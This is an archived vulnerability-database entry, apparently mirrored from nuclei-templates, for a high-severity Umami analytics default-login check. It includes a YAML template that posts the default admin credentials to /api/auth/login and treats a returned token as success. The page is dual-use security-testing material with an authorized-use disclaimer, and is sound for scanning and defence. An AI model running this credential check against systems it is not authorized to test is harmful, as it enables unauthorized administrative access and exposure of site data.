---
title: 'umami-default-login: Umami Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Umami Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/umami/umami-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ydiU54f9v76VIMQCdfucXz1zzrsAUgxWuVEh_d1NHUWqqKyrk21g-9kSJTWpO5VFRe3Hj3eI7w
references:
- https://umami.is/docs/login
- https://github.com/umami-software/umami/issues/4083
- https://dustinrue.com/2024/03/basic-umami-setup-guide/
- https://github.com/projectdiscovery/nuclei-templates/issues/7163
- https://station.railway.com/templates/umami-2fa7f7bc
- https://s4e.io/tools/umami-default-login-scanner
- https://www.atlantic.net/dedicated-server-hosting/how-to-install-umami-analytics-on-ubuntu-22-04/
- https://docs.umami.is/docs/api/authentication
- https://konstantintutsch.com/blog/a-complete-guide-to-umami/
- https://mariushosting.com/how-to-install-umami-on-your-synology-nas/
---

# umami-default-login: Umami Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ydiU54f9v76VIMQCdfucXz1zzrsAUgxWuVEh_d1NHUWqqKyrk21g-9kSJTWpO5VFRe3Hj3eI7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Umami Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Umami default admin credentials were discovered.

## PoC

```yaml
id: umami-default-login

info:
  name: Umami Default Login
  author: barthy.koeln
  severity: high
  description: |
    Umami default admin credentials were discovered.
  reference:
    - https://umami.is/docs/login
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: umami,default-login,vuln

http:
  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json; charset=utf-8

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - umami

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"token":'
          - '"username":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a0046304402207d0c52b911cd9e676a1a5e898aa478852d8bd8598d73a76d60ef98819ad0722d0220782415af7e118200ea4e7282b9f9c53125ec0e27f0cef8b2a4bb06c07c316468:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_umami-default-login-umami-default-login.yaml`](../../pocs/2025/2025_umami-default-login-umami-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/umami/umami-default-login.yaml
- https://umami.is/docs/login
- https://github.com/umami-software/umami/issues/4083
- https://dustinrue.com/2024/03/basic-umami-setup-guide/
- https://github.com/projectdiscovery/nuclei-templates/issues/7163
- https://station.railway.com/templates/umami-2fa7f7bc
- https://s4e.io/tools/umami-default-login-scanner
- https://www.atlantic.net/dedicated-server-hosting/how-to-install-umami-analytics-on-ubuntu-22-04/
- https://docs.umami.is/docs/api/authentication
- https://konstantintutsch.com/blog/a-complete-guide-to-umami/
- https://mariushosting.com/how-to-install-umami-on-your-synology-nas/
